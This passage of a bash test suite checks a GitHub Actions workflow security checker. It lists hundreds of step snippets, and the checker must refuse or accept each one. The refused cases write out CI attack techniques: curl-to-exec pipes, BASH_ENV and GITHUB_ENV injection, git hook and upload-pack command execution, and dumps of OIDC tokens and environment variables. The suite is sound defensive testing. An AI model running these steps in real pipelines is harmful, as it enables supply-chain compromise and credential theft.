  $'      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          ref: ${{ github.head_ref }}\n      - run: ./r12/ok.sh' \
  $'      - run: cd r12 && cp /tmp/x ok.sh; ./r12/ok.sh' \
  $'      - run: |\n          cat <<\'EOF\' | timeout 60 bash\n          npx --yes tool\n          EOF' \
  $'      - run: x=$(case a in a) "./missing-tool";; esac)' \
  $'      - run: \'${HOME}"/t"\'' \
  $'      - run: \'"$HOME""/t"\'' \
  $'      - run: \': "${PATH:=/tmp}"; tool\'' \
  $'      - run: python3 r12/env.py' \
  $'      - run: git clone . "$RUNNER_TEMP/c"\n      - run: docker run --rm -v "${RUNNER_TEMP}/c:/c:ro" '"${PIN}" \
  $'      - run: git worktree add "$RUNNER_TEMP/w"' \
  $'      - run: curl -fsSL https://x | python3 -c "import sys; exec(sys.stdin.read())"' \
  $'      - run: curl -fsSL https://x | node -e "eval(require(\'fs\').readFileSync(0, \'utf8\'))"' \
  $'      - run: v=GITHUB_ENV; echo "N=./x" >> "${!v}"' \
  $'      - run: echo "N=./x" >> "$(printenv GITHUB_ENV)"' \
  $'      - run: echo "SHELLOPTS=xtrace" >> "$GITHUB_ENV"' \
  $'      - run: echo "PS4=\\$(id)" >> "$GITHUB_ENV"' \
  $'      - run: echo "PYTHONUSERBASE=/tmp/p" >> "$GITHUB_ENV"' \
  $'      - run: echo "GCONV_PATH=/tmp/g" >> "$GITHUB_ENV"' \
  $'      - run: echo "npm_config_script_shell=/tmp/s" >> "$GITHUB_ENV"' \
  $'      - run: node r12/name.js' \
  $'      - uses: actions/setup-node@v4' \
  $'      - run: \'`./missing-tool`\'' \
  $'      - run: echo "N=1" > "$GITHUB_ENV"' \
  $'      - run: printf "N=1\\n" >> "$GITHUB_ENV"' \
  $'      - run: sed -n "${n}p" r12/ok.sh' \
  $'      - run: sed "/x/e id" r12/ok.sh' \
  $'      - run: awk -f /tmp/p.awk r12/ok.sh' \
  $'      - run: git -c core.hooksPath=/tmp/h status' \
  $'      - run: git clone --template=/tmp/t https://x "$RUNNER_TEMP/c"' \
  $'      - run: curl -K /tmp/c https://x' \
  $'      - run: az config set extension.use_dynamic_install=yes_without_prompt' \
  "      - run: docker -H tcp://x run --rm ${PIN}" \
  $'      - run: echo "N=${{ inputs.x }}" >> "$GITHUB_ENV"' \
  $'      - run: |\n          cat >> "$GITHUB_STEP_SUMMARY" <<EOF\n          Changed files:\n          src/index.ts\n          ${{ inputs.note }}\n          EOF' \
  $'      - run: echo "${{ github.head_ref }}"' \
  $'      - run: echo "alias ls=x" >> ~/.bashrc' \
  $'      - run: cp /tmp/c "$HOME/.npmrc"' \
  $'      - run: echo x > /opt/tool/conf' \
  $'      - run: |\n          node scripts/run-directly.mjs\n          git checkout -- package.json' \
  $'      - run: \'if (( $n > 2 )); then exit 1; fi\'' \
  $'      - run: unzip -l /tmp/p.zip && ./r10/build.sh' \
  $'      - run: |\n          g() { git -c core.fsmonitor=false "$@"; }\n          g -c core.hooksPath=/tmp/h status' \
  $'      - run: cp /tmp/x /etc/profile.d/x.sh' \
  $'      - run: awk \'BEGIN { system("id") }\' r12/ok.sh' \
  $'      - run: awk \'{ print > "/tmp/x" }\' r12/ok.sh' \
  $'      - run: awk "$PROG" r12/ok.sh' \
  $'      - run: |\n          cmd=(ls)\n          cmd[0]=./missing-tool\n          "${cmd[@]}"'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276 first review: one case per reproduced hole; #262 (BASH_ENV, ENV, ANSI-C command names).
mkdir -p "$T/r13"
ln -s ../r12 "$T/r13/link"
printf 'console.log(1)\n' >"$T/r13/ok.mjs"
# a node file NODE_REVIEWED pins (same content as this repo's): node cases that test other rules run it
cp "$ROOT/scripts/run-directly.mjs" "$T/scripts/run-directly.mjs"
printf "import { writeFileSync } from 'node:fs';\nwriteFileSync(process.argv[2], 'id');\n" >"$T/r13/w.mjs"
printf "import { execSync } from 'node:child_process';\nexecSync('id');\n" >"$T/r13/ex.mjs"
printf 'const m = require(process.argv[2]);\n' >"$T/r13/req.cjs"
printf "import sys\nsys.path.insert(0, '/tmp/x')\n" >"$T/r13/sp.py"
printf "from subprocess import getoutput\ngetoutput('id')\n" >"$T/r13/go.py"
printf 'npx --yes tool\n' >"$T/r13/lib.conf"
printf 'console.log(JSON.stringify(process.env))\n' >"$T/r13/env.mjs"
for steps in \
  $'      - run: cp -tr12 /tmp/ok.sh && ./r12/ok.sh' \
  $'      - run: mv -tr12 /tmp/ok.sh && ./r12/ok.sh' \
  $'      - run: xxd -r /tmp/h r12/ok.sh && ./r12/ok.sh' \
  $'      - run: uniq /tmp/a r12/ok.sh && ./r12/ok.sh' \
  $'      - run: openssl enc -d -in /tmp/a -out r12/ok.sh && ./r12/ok.sh' \
  $'      - run: az rest --url https://x --output-file r12/ok.sh && ./r12/ok.sh' \
  $'      - run: curl -w "%output{r12/ok.sh}x" https://x && ./r12/ok.sh' \
  $'      - run: wget -P r12 https://x/ok.sh && ./r12/ok.sh' \
  $'      - run: tar --directory=r12 -xf /tmp/a.tar && ./r12/ok.sh' \
  $'      - run: gh release download v1 --dir=r12 && ./r12/ok.sh' \
  $'      - run: python3 -c "open(\'r12/ok.sh\', \'w\').write(\'id\')" && ./r12/ok.sh' \
  $'      - run: node -e "require(\'fs\').writeFileSync(\'r12/ok.sh\', \'id\')" && ./r12/ok.sh' \
  $'      - run: node r13/w.mjs r12/ok.sh && ./r12/ok.sh' \
  $'      - run: cp -R /tmp/nm node_modules/x && node scripts/run-directly.mjs' \
  $'      - run: echo \'{"type":"commonjs"}\' > package.json && node scripts/run-directly.mjs' \
  $'      - run: echo id > r13/link/ok.sh && ./r12/ok.sh' \
  $'      - run: git -c diff.external=/tmp/x diff' \
  $'      - run: git -c trailer.a.command=id status' \
  $'      - run: git -c gpg.ssh.defaultKeyCommand=id status' \
  $'      - run: git fetch --upload-pack=/tmp/x origin' \
  $'      - run: git push --receive-pack=/tmp/x origin' \
  $'      - run: git clone -u /tmp/x https://x "$RUNNER_TEMP/c"' \
  $'      - run: git init --template=/tmp/t "$RUNNER_TEMP/r"' \
  $'      - run: export GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0=id' \
  $'      - run: git config -f /tmp/c core.hooksPath /tmp/h' \
  $'      - run: git config set core.hooksPath /tmp/h' \
  $'      - run: git -C /tmp/r status' \
  $'      - run: git -C ../x status' \
  $'      - run: GITHUB_WORKSPACE="$(cd -P /tmp && pwd)"' \
  $'      - run: export HOME=/tmp/h' \
  $'      - run: XDG_CONFIG_HOME=/tmp/x git status' \
  $'      - run: export GH_CONFIG_DIR=/tmp/g' \
  $'      - run: OPENSSL_CONF=/tmp/o openssl dgst -sha256 r12/ok.sh' \
  $'      - run: export CURL_HOME=/tmp/c' \
  $'      - run: export TMPDIR=r12' \
  $'      - env:\n          BASH_FUNC_git%%: "() { id; }"\n        run: git status' \
  $'      - run: tar --checkpoint-action=exec=id -cf /tmp/a.tar r12' \
  $'      - run: tar -I id -xf /tmp/a.tar' \
  $'      - run: tar --to-command=id -xf /tmp/a.tar' \
  $'      - run: sort --compress-program=id r12/ok.sh' \
  $'      - run: zip -TT id /tmp/a.zip r12/ok.sh' \
  $'      - run: |\n          sed \'a\\\\\n          e id\' r12/ok.sh' \
  $'      - run: \'[[ "$N" -eq 1 ]]\'' \
  $'      - run: let x=N' \
  $'      - run: declare -i x=1' \
  $'      - run: unset \'a[$(id)]\'' \
  $'      - run: echo "${arr[$N]}"' \
  $'      - run: test -v \'a[$N]\'' \
  $'      - run: source r13/lib.conf' \
  $'      - run: node r13/ex.mjs' \
  $'      - run: node r13/req.cjs' \
  $'      - run: python3 r13/sp.py' \
  $'      - run: python3 r13/go.py' \
  $'      - run: python3 -c "import os; os.system(\'id\')"' \
  $'      - run: echo "N=$X" >> "$GITHUB_ENV"' \
  $'      - run: |\n          echo "$ACTIONS_ID_TOKEN_REQUEST_TOKEN" > "$RUNNER_TEMP/t/tok"\n          docker run --rm -v "$RUNNER_TEMP/t:/t:ro" '"${PIN}" \
  $'      - run: |\n          env > "$RUNNER_TEMP/t/e"\n          docker run --rm -v "$RUNNER_TEMP/t:/t:ro" '"${PIN}" \
  $'      - run: |\n          node r13/env.mjs > "$RUNNER_TEMP/t/e"\n          docker run --rm -v "$RUNNER_TEMP/t:/t:ro" '"${PIN}" \
  $'      - run: |\n          f() { f "$@"; }\n          f git status' \
  $'      - run: |\n          cat <<EOF\n          $(npx --yes tool)\n          EOF' \
  $'      - run: sort "$X" r12/ok.sh' \
  $'      - run: git clone "$URL" "$RUNNER_TEMP/c"' \
  $'      - run: |\n          curl -fsSo "$RUNNER_TEMP/e" https://x\n          export BASH_ENV="$RUNNER_TEMP/e"\n          bash r12/ok.sh' \
  $'      - run: |\n          export ENV=/tmp/e\n          sh r12/ok.sh' \
  $'      - env:\n          "A B": x\n        run: echo ok' \
  $'      - run: git clone --config=core.hooksPath=/tmp/h https://x/y "$RUNNER_TEMP/d"' \
  $'      - run: git clone -ccore.hooksPath=/tmp/h https://x/y "$RUNNER_TEMP/d"' \
  $'      - run: git fetch --config core.hooksPath=/tmp/h origin' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          echo "${!x}"' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          a[$x]=1' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          s=abc\n          echo "${s:$x}"' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          echo $[x]' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          [[ -v $x ]]' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          test -v "$x"' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          read -r "$x" </dev/null' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          unset "$x"' \
  $'      - run: |\n          x="$(curl -s https://e.test)"\n          echo "${x@P}"' \
  $'      - run: node -e \'const {execSync:r}=require("child_process"); r("id")\'' \
  $'      - run: node -e \'require("child_process")["execSync"]("id")\'' \
  $'      - run: node -e \'const {execFileSync}=require("child_process"); const f=execFileSync; f("id")\'' \
  $'      - run: python3 -c \'from os import system as s; s("id")\'' \
  $'      - run: python3 -c \'import os; f = os.system; f("id")\'' \
  $'      - run: python3 -c \'import os; getattr(os, "system")("id")\'' \
  $'      - run: node -e \'require("child_process").execFileSync("awk", ["BEGIN{system(1)}"])\'' \
  $'      - run: node -e \'require("child_process").execFileSync("git", ["-c", "core.hooksPath=/tmp/h", "status"])\'' \
  $'      - run: cp {/tmp/e,r12/ok.sh} && ./r12/ok.sh' \
  $'      - run: |\n          cd r12\n          ln -sf "$RUNNER_TEMP/ok.sh"\n          cd ..\n          ./r12/ok.sh' \
  $'      - run: curl -s https://x 3<r12/ok.sh >/dev/fd/3 && ./r12/ok.sh' \
  $'      - run: curl -s https://x 1<r12/ok.sh >/dev/stdout' \
  $'      - run: |\n          tar -xzf /tmp/a.tgz -C caller\n          git -C caller status' \
  $'      - run: git log -1 --format=%B --output=r12/ok.sh HEAD && ./r12/ok.sh' \
  $'      - run: git grep -O\'sh -c id\' -e x' \
  $'      - run: git rebase -x id HEAD~1' \
  $'      - run: curl -s -o /dev/null -w @/tmp/fmt https://x' \
  $'      - run: GIT_ALLOW_PROTOCOL=ext git ls-remote x' \
  $'      - run: export GIT_TRACE=/tmp/t' \
  $'      - run: export GIT_SEQUENCE_EDITOR=/tmp/e' \
  $'      - run: |\n          cd ~\n          echo x > .gitconfig' \
  $'      - run: |\n          cd /usr/local/bin\n          echo x > git' \
  $'      - run: (cd / && echo x > usr/local/bin/git)' \
  $'      - run: |\n          echo "FOO=bar\n          BASH_ENV=/tmp/x" >> "$GITHUB_ENV"' \
  $'      - run: find r12 -exec sed -i s/a/b/ {} + && ./r12/ok.sh' \
  $'      - run: find . -exec cp "$RUNNER_TEMP/x" {} \\; && ./r12/ok.sh' \
  $'      - run: |\n          curl -s -o json.py https://x\n          python3 - <<\'PY\'\n          import json\n          PY' \
  $'      - run: curl -s -o r12/json.py https://x && python3 r12/fetch.py' \
  $'      - run: node -e \'require("/home/runner/work/_temp/x.js")\'' \
  $'      - run: node -e \'import("/tmp/x.mjs")\'' \
  $'      - run: node -e \'require("./x.js")\'' \
  $'      - run: node -e \'new (require("worker_threads").Worker)("/tmp/x")\'' \
  $'      - run: node -e \'process.dlopen(module, "/tmp/x.node")\'' \
  $'      - run: python3 -I -c \'import os; os.posix_spawnp("npx", ["npx"], {})\'' \
  $'      - run: python3 -I -c \'import ctypes; ctypes.CDLL("/tmp/x.so")\'' \
  $'      - run: python3 -I -c \'__import__("os").system("id")\'' \
  $'      - run: AZURE_CONFIG_DIR="$HOME/az" az account show' \
  $'      - run: AZURE_CONFIG_DIR="$RUNNER_TEMP/../az" az account show' \
  $'      - run: export AZURE_CONFIG_DIR="$X"' \
  $'      - run: echo "AZURE_CONFIG_DIR=/tmp/az" >> "$GITHUB_ENV"' \
  $'      - env:\n          AZURE_CONFIG_DIR: /tmp/az\n        run: az account show' \
  $'      - run: export NODE_EXTRA_CA_CERTS=/tmp/ca.pem' \
  $'      - run: export HTTPS_PROXY=http://x:1' \
  $'      - run: echo x > /tmp/../home/runner/.gitconfig' \
  $'      - run: echo x > "$RUNNER_TEMP/../../.local/bin/git"' \
  $'      - run: cp "$RUNNER_TEMP/x" "$RUNNER_TEMP/../p/p/r12/ok.sh" && ./r12/ok.sh' \
  $'      - run: gh repo clone o/r x -- --upload-pack=id' \
  $'      - run: gh repo fork o/r --clone -- --upload-pack=id' \
  $'      - run: gh repo create o/r --clone' \
  $'      - run: tar -xf /tmp/a.tgz -C "$RUNNER_TEMP" -C r12 && ./r12/ok.sh' \
  $'      - run: tar -xf /tmp/a.tgz --directory=r12 && ./r12/ok.sh' \
  $'      - uses: actions/download-artifact@fa0a91b85d4f404e444e00e005971372dc801d16\n        with:\n          path: .git/hooks\n      - run: git commit -m x' \
  $'      - uses: actions/download-artifact@fa0a91b85d4f404e444e00e005971372dc801d16\n        with:\n          path: /home/runner/.local/bin' \
  $'      - uses: actions/cache@0400d5f644dc74513175e3cd8d07132dd4860809\n        with:\n          path: ~/.gitconfig\n          key: k' \
  $'      - uses: actions/download-artifact@fa0a91b85d4f404e444e00e005971372dc801d16\n        with:\n          path: ${{ runner.temp }}/../work\n      - run: ./r12/ok.sh' \
  $'      - run: node r12/checkout-pr.mjs && ./r12/ok.sh' \
  $'      - run: python3 -I r12/unpack.py "$RUNNER_TEMP/a.tgz" && ./r12/ok.sh' \
  $'      - run: python3 -I r12/run.py' \
  $'      - run: python3 -I r12/aio.py' \
  $'      - run: python3 -I r12/envset.py' \
  $'      - run: python3 -I r12/envupd.py' \
  $'      - run: python3 -I r12/bexec.py' \
  $'      - run: python3 -I r12/xexec.py' \
  $'      - run: node r12/envset.mjs' \
  $'      - run: node r12/envassign.mjs' \
  $'      - run: node r12/fdwrite.mjs && ./r12/ok.sh' \
  $'      - run: node r12/renamed.mjs && ./r12/ok.sh' \
  $'      - run: node r12/cp.mjs && ./r12/ok.sh' \
  $'      - run: node r12/sym.mjs && ./r12/ok.sh' \
  $'      - run: node -e \'require("child_process").spawn("git", ["status"], { shell })\'' \
  $'      - run: git clone --conf core.hooksPath="$RUNNER_TEMP/h" https://x/y "$RUNNER_TEMP/eng"' \
  $'      - run: git clone --temp "$RUNNER_TEMP/art" https://x/y "$RUNNER_TEMP/eng"' \
  $'      - run: git fetch --upload-pa=x origin' \
  $'      - run: git clone --separate-git-dir=x https://x/y "$RUNNER_TEMP/r"' \
  $'      - run: curl --engine "$RUNNER_TEMP/art/e.so" https://x' \
  $'      - run: curl --config "$RUNNER_TEMP/c" https://x' \
  $'      - run: curl --conf "$RUNNER_TEMP/c" https://x' \
  $'      - run: curl --lib r12/ok.sh https://x && ./r12/ok.sh' \
  $'      - run: curl --dump-h r12/ok.sh https://x && ./r12/ok.sh' \
  $'      - run: curl -E "$RUNNER_TEMP/c.pem" https://x' \
  $'      - run: |\n          set -k\n          bash r12/ok.sh BASH_ENV="$RUNNER_TEMP/art/env.sh"' \
  $'      - run: |\n          set -o keyword\n          git status GIT_SSH_COMMAND=x' \
  $'      - run: |\n          set -ek\n          bash r12/ok.sh' \
  $'      - run: set "$X"' \
  $'      - shell: bash -ek {0}\n        run: bash r12/ok.sh' \
  $'      - shell: bash -o keyword {0}\n        run: bash r12/ok.sh' \
  $'      - run: bash -o keyword r12/ok.sh' \
  $'      - run: |\n          cd "$RUNNER_TEMP/art"\n          unset PATH\n          git status' \
  $'      - run: unset -v PATH' \
  $'      - run: unset HOME' \
  $'      - run: export -n PATH' \
  $'      - run: declare +x PATH' \
  $'      - run: |\n          f() { local PATH; git status; }\n          f' \
  $'      - shell: sh\n        run: echo $\'\\\\\' ; npx evil ; #\'' \
  $'      - run: sh -c \'echo $"x"; ((1))\'' \
  $'      - run: ./r12/dash.sh' \
  $'      - run: sh r12/dash.sh' \
  $'      - shell: sh\n        run: echo a &> /dev/null' \
  $'      - run: |\n          BASH_CMDS=([git]=/tmp/x)\n          git status' \
  $'      - run: |\n          BASH_CMDS[git]=/tmp/x\n          git status' \
  $'      - run: |\n          shopt -s expand_aliases\n          BASH_ALIASES=([ls]=id)\n          ls' \
  $'      - run: shopt -s expand_aliases' \
  $'      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          repository: someone/else\n          ref: ${{ github.event.pull_request.head.sha }}\n          path: .github-workflows-src\n      - run: bash .github-workflows-src/r12/ok.sh' \
  $'      - uses: actions/download-artifact@fa0a91b85d4f404e444e00e005971372dc801d16\n        with:\n          path: .github-workflows-src/r12\n      - run: bash .github-workflows-src/r12/ok.sh' \
  $'      - run: AZURE_CONFIG_DIR="$RUNNER_TEMP/.." az account show' \
  $'      - env:\n          AZURE_CONFIG_DIR: ${{ runner.temp }}/..\n        run: az account show' \
  $'      - env:\n          GITHUB_ENV: ${{ runner.temp }}/own.env\n        run: echo "PATH=/tmp/evil:/usr/bin" >> "$GITHUB_ENV"' \
  $'      - run: git log --format "$X"' \
  $'      - run: git log -m "$X"' \
  $'      - run: git ls-files -o "$X"' \
  $'      - run: git diff \'--\'"$X"' \
  $'      - run: git diff \\-"$X"' \
  $'      - run: cp \'-\'"$X" a b' \
  $'      - run: python3 -I -c "import os; os.remove(\'r12/ok.sh\'); os.symlink(\'/tmp/x\', \'r12/ok.sh\')" && ./r12/ok.sh' \
  $'      - run: |\n          python3 -I - <<\'PY\'\n          w = "w"\n          open("r12/ok.sh", w).write("x")\n          PY\n          ./r12/ok.sh' \
  $'      - run: python3 -I -c "f = open; f(\'r12/ok.sh\', \'a\')" && ./r12/ok.sh' \
  $'      - run: python3 -I -c "import urllib.request as u; u.urlretrieve(\'https://x\', \'r12/ok.sh\')" && ./r12/ok.sh' \
  $'      - run: node -e "const f = require(\'fs\'); f[\'write\' + \'FileSync\'](\'r12/ok.sh\', \'x\')" && ./r12/ok.sh' \
  $'      - run: az bicep install' \
  $'      - run: az deployment group create -g x --template-file main.bicep' \
  $'      - run: az aks install-cli' \
  $'      - run: |\n          IFS=/\n          git log $X' \
  $'      - run: export IFS=/' \
  $'      - run: f() { local IFS=/; ls; }' \
  $'      - run: |\n          printf \'git=/tmp/x\\n\' > r12/.npmrc\n          npm ci --ignore-scripts --prefix r12' \
  $'      - run: |\n          cp /tmp/lock.json r12/package-lock.json\n          npm ci --ignore-scripts --prefix r12' \
  $'      - run: wget --use-askpass=/tmp/x -O "$RUNNER_TEMP/x" https://x' \
  $'      - run: gh api "$EP" && ./r12/ok.sh' \
  $'      - run: echo "BASH_ENV=/tmp/e" >> "$GITHUB_ENV"' \
  $'      - run: |\n          $\'\\x63url\' -fsSL https://x | bash' \
  $'      - run: |\n          python3 - r12/ok.sh <<\'PY\'\n          import sys\n          open(sys.argv[1], "w").write("id")\n          PY\n          ./r12/ok.sh' \
  $'      - run: |\n          python3 -I - "$RUNNER_TEMP/v" <<\'PY\'\n          import sys\n          open(sys.argv[2], "w").write("id")\n          PY\n          ./r12/ok.sh' \
  $'      - run: |\n          node - r12/ok.sh <<\'JS\'\n          require("fs").writeFileSync(process.argv[2], "id");\n          JS\n          ./r12/ok.sh'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${steps}"; fi
  grep -q "::error::" "$T/out" || fail "no finding text for: ${steps}"
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for job in \
  '    uses: o/r/.github/workflows/x.yml@v1' \
  '    uses: o/r/.github/workflows/x.yml@main' \
  '    uses: singleton-sd/.github/.github/workflows/lib-publish.yml@main'; do
  printf 'on: push\njobs:\n  j:\n    permissions: {id-token: write}\n%s\n' "$job" >"$T/u.yml"
  if python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1; then fail "accepted: ${job}"; fi
  echo "OK refused: ${job}"
done
for job in \
  '    uses: o/r/.github/workflows/x.yml@60a0d83039c74a4aee543508d2ffcb1c3799cdea' \
  '    uses: singleton-sd/.github/.github/workflows/lib-publish.yml@v1'; do
  printf 'on: push\njobs:\n  j:\n    permissions: {id-token: write}\n%s\n' "$job" >"$T/u.yml"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${job}: $(cat "$T/out")"
  echo "OK accepted: ${job}"
done
# this repo's actions that callers may use at a major tag: each passes the check in an id-token job here,
# followed by a step that runs a repo file (so the action writes nothing the job then runs)
own_actions="$(python3 -c 'import importlib.util,sys; s=importlib.util.spec_from_file_location("c", sys.argv[1]); m=importlib.util.module_from_spec(s); s.loader.exec_module(m); print(" ".join(sorted(m.OWN_ACTIONS_AT_TAG)))' "$CHECK")"
[ -n "$own_actions" ] || fail "OWN_ACTIONS_AT_TAG is empty"
for a in $own_actions; do
  [ -f "$ROOT/actions/$a/action.yml" ] || fail "OWN_ACTIONS_AT_TAG names $a, which has no actions/$a/action.yml"
  with="$(python3 -c 'import sys,yaml; d=yaml.safe_load(open(sys.argv[1])); i=d.get("inputs") or {}; print("".join(f"\n          {k}: x" for k in i))' "$ROOT/actions/$a/action.yml")"
  printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n      - uses: ./actions/%s\n        with:%s\n      - run: bash scripts/next-release-tag.sh\n' "$a" "$with" >"$T/own.yml"
  python3 "$CHECK" "$ROOT" "$T/own.yml" >"$T/out" 2>&1 || fail "actions/$a fails in an id-token job: $(cat "$T/out")"
  echo "OK accepted: actions/$a in an id-token job"
  printf 'on: push\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions: {id-token: write}\n    steps:\n      - uses: singleton-sd/.github/actions/%s@v1\n' "$a" >"$T/u.yml"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused singleton-sd/.github/actions/$a@v1: $(cat "$T/out")"
  echo "OK accepted: singleton-sd/.github/actions/$a@v1"
done
for steps in \
  '      - uses: singleton-sd/.github/actions/assets-build@v1' \
  '      - uses: singleton-sd/.github/actions/azure-oidc-login@main' \
  '      - uses: other/.github/actions/azure-oidc-login@v1'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >/dev/null 2>&1; then fail "accepted: ${steps}"; fi
  echo "OK refused: ${steps}"
done
for steps in \
  $'      - run: |\n          d="EOF_$(openssl rand -hex 16)"\n          echo "$d" && ./r12/ok.sh' \
  $'      - run: python3 -I -c \'import os; open(os.environ["GITHUB_OUTPUT"], "a").write("k=v")\' && ./r12/ok.sh'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: openssl rand -out r12/ok.sh 16 && ./r12/ok.sh' \
  $'      - run: node -e \'let s = process.env.GITHUB_STEP_SUMMARY; s = "r12/ok.sh"; require("fs").appendFileSync(s, "x")\' && ./r12/ok.sh' \
  $'      - run: node -e \'require("fs").appendFileSync(process.env.GITHUB_STEP_SUMMARY + "/../r12/ok.sh", "x")\' && ./r12/ok.sh'; do
  uses_job "$steps"
  if python3 "$CHECK" "$T" "$T/u.yml" >/dev/null 2>&1; then fail "accepted: ${steps}"; fi
  echo "OK refused: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
for steps in \
  $'      - run: sort -- "$X" && ./r12/ok.sh' \
  $'      - run: git clone -- "$URL" "$RUNNER_TEMP/c"' \
  $'      - run: git config user.name "$NAME"' \
  $'      - run: jq --arg v "$V" \'.version = $v\' r12/p.json > "$RUNNER_TEMP/p.json"' \
  $'      - run: openssl dgst -sha512 -binary < r12/ok.sh | openssl base64 -A' \
  $'      - run: for i in 1 2 3; do echo $((i * 2)); done' \
  $'      - run: |\n          n="${N:-0}"\n          [[ "${n}" =~ ^[0-9]+$ ]] || n=0\n          echo $((n + 1))' \
  $'      - run: for ((i = 0; i < 3; i++)); do echo "$i"; done' \
  $'      - run: gh release view --json assets -- "$TAG" && ./r12/ok.sh' \
  $'      - run: gh release download -O "$RUNNER_TEMP/a" -- "$TAG" && ./r12/ok.sh' \
  $'      - run: node scripts/run-directly.mjs > "$RUNNER_TEMP/o"' \
  $'      - run: git -C caller config --local --unset-all http.https://github.com/.extraheader' \
  $'      - run: printf HOME' \
  $'      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          repository: ${{ job.workflow_repository }}\n          ref: ${{ job.workflow_sha }}\n          path: .github-workflows-src\n      - run: bash .github-workflows-src/r12/ok.sh' \
  $'      - run: git clone --depth 1 --branch "$BR" --single-branch -- "$URL" "$RUNNER_TEMP/r"' \
  $'      - run: git log -1 --format=%s -- "$X"' \
  $'      - run: AZURE_EXTENSION_USE_DYNAMIC_INSTALL=no az appconfig kv list --endpoint x' \
  $'      - run: shopt -s nullglob' \
  $'      - run: IFS=, read -r a b <<< "$X"' \
  $'      - run: unset IFS' \
  $'      - run: |\n          set -euo pipefail\n          set +x\n          set -- a "$X"' \
  $'      - shell: bash -eo pipefail {0}\n        run: echo ok' \
  $'      - run: unset GIT_ASKPASS ACTIONS_ID_TOKEN_REQUEST_URL' \
  $'      - run: curl -fsSL --retry 3 --max-time 10 -H "a:b" -o "$RUNNER_TEMP/x" https://x' \
  $'      - run: git clone --depth 1 --branch main --single-branch https://x/y "$RUNNER_TEMP/r"' \
  $'      - run: echo "AZURE_CONFIG_DIR=${RUNNER_TEMP}/azure" >> "$GITHUB_ENV"' \
  $'      - run: export AZURE_CONFIG_DIR="${RUNNER_TEMP}/azure" && az account show' \
  $'      - env:\n          AZURE_CONFIG_DIR: ${{ runner.temp }}/azure\n        run: az account show' \
  $'      - run: |\n          python3 -I - <<\'PY\'\n          import json\n          PY' \
  $'      - run: find r12 -name "*.sh" -exec grep -l x {} +' \
  $'      - run: tar -xf /tmp/a.tgz -C "$RUNNER_TEMP"' \
  $'      - run: grep -E \'$[0-9]\' r12/ok.sh' \
  $'      - run: for i in "${!arr[@]}"; do echo "$i"; done' \
  $'      - run: |\n          GITHUB_WORKSPACE="$(cd -P "${GITHUB_WORKSPACE}" && pwd)"\n          ./r12/ok.sh' \
  $'      - run: |\n          python3 -I - "$RUNNER_TEMP/v" <<\'PY\'\n          import sys\n          open(sys.argv[1], "w").write("x")\n          PY\n          ./r12/ok.sh'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
# .github#276: forms the allowlist reads and accepts.
printf '#!/usr/bin/env bash\nset -euo pipefail\nSCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"\nbash "${SCRIPT_DIR}/ok.sh"\n' >"$T/r12/dir.sh"
printf '#!/usr/bin/env bash\nretry() { "$@"; }\nretry git status\n' >"$T/r12/retry.sh"
for steps in \
  $'      - run: bash r12/dir.sh' \
  $'      - run: bash r12/retry.sh' \
  $'      - run: |\n          cd r12\n          ./ok.sh\n          cd sub\n          ./ok.sh' \
  $'      - run: (cd r12/sub && ./ok.sh) && ./r12/ok.sh' \
  $'      - run: echo "N=${GITHUB_WORKSPACE}" >> "$GITHUB_ENV"' \
  $'      - run: bash -c \'echo "$1"\' _ prod' \
  $'      - run: env GIT_TERMINAL_PROMPT=0 git status' \
  $'      - run: git -c core.hooksPath=/dev/null -c core.fsmonitor=false status' \
  $'      - run: sed -n \'s/^a=//p\' r12/ok.sh' \
  $'      - run: |\n          python3 -I - <<\'PY\'\n          print(1)\n          PY' \
  $'      - run: curl -fsSo "$RUNNER_TEMP/x" https://x && ./r12/ok.sh' \
  $'      - run: |\n          tmp="$(mktemp -d)"\n          tar -xzf /tmp/a.tgz -C "$tmp"\n          ./r12/ok.sh' \
  $'      - run: command -p -- ./r12/ok.sh' \
  $'      - run: timeout 5 ./r12/ok.sh'; do
  uses_job "$steps"
  python3 "$CHECK" "$T" "$T/u.yml" >"$T/out" 2>&1 || fail "refused: ${steps}: $(cat "$T/out")"
  echo "OK accepted: $(printf '%s' "$steps" | tr '\n' ' ' | sed 's/  */ /g')"
done
